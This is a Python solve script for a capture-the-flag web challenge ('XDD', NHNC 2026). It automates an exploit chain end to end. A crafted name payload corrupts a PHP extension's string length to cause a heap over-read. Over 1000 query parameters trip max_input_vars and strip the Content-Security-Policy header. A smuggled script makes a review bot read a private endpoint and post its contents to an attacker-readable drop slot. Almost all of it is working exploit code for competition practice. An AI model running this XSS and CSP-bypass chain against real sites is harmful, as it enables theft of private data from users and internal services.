#!/usr/bin/env python3
"""
XDD (whale120, NHNC 2026) -- flag-capturing solve script.

Chain (see writeup/archive/writeup.md for the full explanation):

  1. folio.so heap primitive: a `name` payload of four apostrophes followed
     by a little-endian u16 length (`b"''''" + struct.pack("<H", 0x1800)`,
     with `memo=""`) makes the extension write a forged, oversized `len`
     into the header of the adjacent returned `memo` zend_string. When
     view.php echoes `$frame['memo']`, PHP reads past the real memo buffer
     into neighbouring heap memory -- which contains the raw (UNESCAPED)
     bytes of the `carry` GET parameter (passed into folio_frame() as
     `reserve`). This gives raw, attacker-controlled HTML in the response
     body.
  2. Padding the same GET request with >1000 query parameters trips PHP's
     default `max_input_vars` (1000) limit. The resulting startup warning
     is written directly to the response body (display_errors=STDOUT)
     BEFORE `page_headers($nonce)` runs in view.php, so every header()
     call there silently no-ops ("headers already sent") -- the response
     ships with NO Content-Security-Policy header at all.
  3. With no CSP, the raw <script> smuggled in via (1) executes
     unconditionally when the review bot's headless Firefox visits the
     URL -- no nonce needed. The script fetches the private same-origin
     `/archive/receipt` (CORS-readable only from 127.0.0.1:8080 /
     localhost:8080) and POSTs the body to our own `/drop.php` slot, which
     we can read back over plain HTTP.

This script drives the real NHNC instancer end-to-end: solves the
instancer's proof-of-work, starts an `xdd` instance, creates the
memo-corrupting note, builds the >1000-param GET path carrying the
exfil <script>, solves the reviewer's own proof-of-work stamp, submits
the internal view.php URL to the reviewer, polls /drop.php for the
result, and tears the instance down. It fires the payload twice with
independent markers so the flag is confirmed via a fresh round-trip
before being trusted.

Usage:
    python3 solve.py
        (starts + deletes its own instance via the public instancer API)
    WEB_URL=http://HOST:PORT/ REVIEW_URL=http://HOST:PORT/ python3 solve.py
        (reuse an already-running instance instead of starting a new one)
"""
from __future__ import annotations

import hashlib
import html
import http.cookiejar
import json
import os
import re
import ssl
import struct
import time
import urllib.error
import urllib.parse
import urllib.request

INSTANCER_BASE = "https://nhnc-whale.whale-tw.com"
CHALLENGE = "xdd"
FLAG_RE = re.compile(r"NHNC\{[^}\r\n]{1,200}\}")

CTX = ssl.create_default_context()
COOKIE_JAR = http.cookiejar.CookieJar()
INSTANCER_OPENER = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(COOKIE_JAR),
    urllib.request.HTTPSHandler(context=CTX),
)


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


APP_OPENER = urllib.request.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=CTX))


# ---------------------------------------------------------------------------
# instancer plumbing (public NHNC instancer API)
# ---------------------------------------------------------------------------

def instancer_api(path: str, method: str = "GET", obj: dict | None = None, timeout: int = 60) -> tuple[int, dict, str]:
    data = json.dumps(obj).encode() if obj is not None else None
    headers = {"User-Agent": "xdd-solve-script"}
    if obj is not None:
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(INSTANCER_BASE + path, data=data, headers=headers, method=method)
    try:
        with INSTANCER_OPENER.open(req, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(2_000_000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(2_000_000).decode("utf-8", "replace")


def has_leading_zero_bits(digest: bytes, bits: int) -> bool:
    full = bits // 8
    if any(digest[i] != 0 for i in range(full)):
        return False
    rest = bits % 8
    return True if rest == 0 else (digest[full] >> (8 - rest)) == 0


def solve_pow(token: str, bits: int) -> str:
    nonce = 0
    while True:
        digest = hashlib.sha256(f"{token}:{nonce}".encode()).digest()
        if has_leading_zero_bits(digest, bits):
            return str(nonce)
        nonce += 1


def extract_urls(instance: dict) -> dict:
    urls: dict[str, str] = {}
    for item in instance.get("connections", []):
        if isinstance(item, dict) and isinstance(item.get("value"), str):
            urls[item.get("name") or item.get("label") or str(len(urls))] = item["value"]
    return urls


def start_instance() -> dict:
    status, _headers, body = instancer_api("/api/pow", "POST", {"challenge": CHALLENGE})
    if status != 200:
        raise RuntimeError(f"pow request failed: {status} {body[:200]}")
    challenge = json.loads(body)
    nonce = solve_pow(challenge["token"], int(challenge["difficulty_bits"]))
    status, _headers, body = instancer_api(
        "/api/instances", "POST",
        {"challenge": CHALLENGE, "pow": {"token": challenge["token"], "nonce": nonce}},
        timeout=240,
    )
    if status != 200:
        raise RuntimeError(f"instance start failed: {status} {body[:300]}")
    return json.loads(body)


def delete_instance(instance: dict) -> None:
    iid = instance.get("id") or instance.get("instance_id")
    if iid:
        instancer_api("/api/instances/" + urllib.parse.quote(str(iid)), "DELETE", timeout=30)


# ---------------------------------------------------------------------------
# app-side plumbing (the challenge's own web app + reviewer bot)
# ---------------------------------------------------------------------------

def app_http(url: str, data: bytes | None = None, headers: dict | None = None, timeout: int = 20) -> tuple[int, dict, bytes]:
    req = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with APP_OPENER.open(req, timeout=timeout) as res:
            return res.status, dict(res.headers), res.read(2_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(2_000_000)


def raw_name() -> bytes:
    """b"''''" + a little-endian u16 length -- the folio.so memo over-read primitive."""
    return b"''''" + struct.pack("<H", 0x1800)


def create_note(web_url: str, slot: str) -> str:
    """POST /draft.php with the corrupting name and an empty memo; returns the
    resulting /view.php?id=... location (relative path)."""
    body = b"&".join([
        b"name=" + urllib.parse.quote_from_bytes(raw_name()).encode(),
        b"memo=",
        b"slot=" + urllib.parse.quote(slot).encode(),
    ])
    status, headers, _body = app_http(
        web_url.rstrip("/") + "/draft.php", body,
        {"Content-Type": "application/x-www-form-urlencoded"},
    )
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft.php failed: {status} {loc!r}")
    return loc


def js_payload(slot: str, marker: str) -> str:
    q = urllib.parse.quote(slot)
    return (
        "<script>"
        "fetch('http://127.0.0.1:9100/archive/receipt')"
        ".then(r=>r.text())"
        f".then(t=>fetch('/drop.php?slot={q}',{{method:'POST',body:{json.dumps(marker + ':')}+t}}))"
        f".catch(e=>fetch('/drop.php?slot={q}',{{method:'POST',body:'ERR:'+e}}))"
        "</script>"
    )


def build_overflow_path(loc: str, slot: str, marker: str, dummy_count: int = 1100) -> str:
    """Rebuild /view.php?id=...&carry=<script>&a=&a=&... (>max_input_vars)."""
    parsed = urllib.parse.urlparse(loc)
    qs = urllib.parse.parse_qs(parsed.query)
    note_id = qs["id"][0]
    params = [("id", note_id), ("carry", js_payload(slot, marker))]
    params.extend(("a", "") for _ in range(dummy_count))
    return "/view.php?" + urllib.parse.urlencode(params)


def get_review_ticket(review_url: str) -> str:
    status, _headers, body = app_http(review_url.rstrip("/") + "/")
    if status != 200:
        raise RuntimeError(f"reviewer GET failed: {status}")
    text = body.decode("utf-8", "replace")
    m = re.search(r'name="ticket" value="([^"]+)"', text)
    if not m:
        raise RuntimeError("reviewer ticket not found")
    return html.unescape(m.group(1))


def solve_stamp(ticket: str, zeros: int = 5) -> str:
    """Reviewer-side proof-of-work: sha256(ticket + ':' + stamp) with `zeros`
    leading hex zeroes (the handout default STAMP_DIFFICULTY)."""
    target = "0" * zeros
    stamp = 0
    while True:
        if hashlib.sha256(f"{ticket}:{stamp}".encode()).hexdigest().startswith(target):
            return str(stamp)
        stamp += 1


def submit_review(review_url: str, internal_url: str) -> dict:
    ticket = get_review_ticket(review_url)
    stamp = solve_stamp(ticket, 5)
    body = urllib.parse.urlencode({"ticket": ticket, "stamp": stamp, "url": internal_url}).encode()
    status, _headers, resp = app_http(
        review_url.rstrip("/") + "/", body,
        {"Content-Type": "application/x-www-form-urlencoded"}, timeout=30,
    )
    return {"status": status, "body": resp.decode("utf-8", "replace")[:500]}


def read_drop(web_url: str, slot: str) -> str:
    status, _headers, body = app_http(web_url.rstrip("/") + "/drop.php?" + urllib.parse.urlencode({"slot": slot}))
    if status != 200:
        return ""
    text = body.decode("utf-8", "replace")
    m = re.search(r"<pre>(.*?)</pre>", text, re.S | re.I)
    return html.unescape(m.group(1)) if m else ""


def poll_drop(web_url: str, slot: str, seconds: int = 60) -> str:
    deadline = time.time() + seconds
    last = ""
    while time.time() < deadline:
        last = read_drop(web_url, slot)
        if FLAG_RE.search(last) or last.startswith("ERR:"):
            return last
        time.sleep(5)
    return last


def leak_is_live(web_url: str, path: str, marker: str) -> bool:
    """Direct (non-reviewer) sanity check: does this exact overflow path
    currently over-read the raw <script> marker into the memo section,
    with the CSP header stripped? Used both to warm up a worker and to
    decide whether it is worth handing the URL to the reviewer at all."""
    status, headers, body = app_http(web_url.rstrip("/") + path)
    text = body.decode("utf-8", "replace")
    return (
        status == 200
        and "Content-Security-Policy" not in headers
        and "<script>" in text.lower()
        and marker in text
    )


def exploit_once(web_url: str, review_url: str, label: str, max_attempts: int = 5) -> tuple[bool, str, str]:
    """Fire the full chain with a fresh marker, retrying with a fresh note
    each time if needed. Returns (success, marker, flag).

    The memo over-read primitive is heap-layout dependent: Apache hands
    each request to whichever prefork worker is next idle, so a fresh
    note's first request does not always line up the `carry` bytes right
    behind the over-read memo chunk. Once a worker HAS serviced one
    folio_frame() call for a given note, a repeat request for that same
    note reliably reuses the same layout -- so each attempt fires the
    overflow path directly first (warm-up + a live sanity check) before
    handing the identical URL to the reviewer; if the direct check is not
    "live", a fresh note/marker is tried instead of wasting a reviewer
    visit on a request that will not leak.
    """
    for attempt in range(1, max_attempts + 1):
        marker = f"XDD_{label}_{attempt}_{int(time.time())}"
        slot = f"xdd_solve_{label}_{attempt}_{int(time.time())}"
        loc = create_note(web_url, slot)
        path = build_overflow_path(loc, slot, marker, dummy_count=1100)
        internal_url = "http://127.0.0.1:8080" + path

        app_http(web_url.rstrip("/") + path)  # warm-up (discarded)
        if not leak_is_live(web_url, path, marker):
            print(f"    [attempt {attempt}] direct over-read not live on this worker, retrying with a fresh note")
            continue

        submit_review(review_url, internal_url)
        result = poll_drop(web_url, slot, seconds=30)
        flags = FLAG_RE.findall(result)
        ok = bool(flags) and marker in result
        if ok:
            return ok, marker, flags[0]
        print(f"    [attempt {attempt}] reviewer visit did not yield the flag within the poll window")
    return False, "", ""


def main() -> int:
    web_url = os.environ.get("WEB_URL", "").strip()
    review_url = os.environ.get("REVIEW_URL", "").strip()
    started_instance = None

    if not (web_url and review_url):
        instance = start_instance()
        started_instance = instance
        urls = extract_urls(instance)
        web_url = urls.get("Web") or urls.get("web") or ""
        review_url = urls.get("Review") or urls.get("review") or ""
        if not (web_url and review_url):
            raise RuntimeError(f"could not extract Web/Review URLs from instance: {urls}")

    try:
        print(f"[*] web={web_url} review={review_url}")
        ok1, marker1, flag1 = exploit_once(web_url, review_url, "first")
        print(f"[*] first fire: success={ok1} marker={marker1} flag={flag1!r}")
        if not ok1:
            print("[!] first fire did not return a flag")
            return 1

        # Independent nonce round-trip: fire again with a fresh marker/slot and
        # confirm the SAME flag comes back under the NEW marker before trusting it.
        ok2, marker2, flag2 = exploit_once(web_url, review_url, "verify")
        print(f"[*] verify fire: success={ok2} marker={marker2} flag={flag2!r}")
        if ok2 and flag2 == flag1:
            print(f"[+] VERIFIED FLAG: {flag1}")
            return 0
        print("[!] verify fire did not reproduce the same flag")
        return 1
    finally:
        if started_instance is not None:
            delete_instance(started_instance)


if __name__ == "__main__":
    raise SystemExit(main())
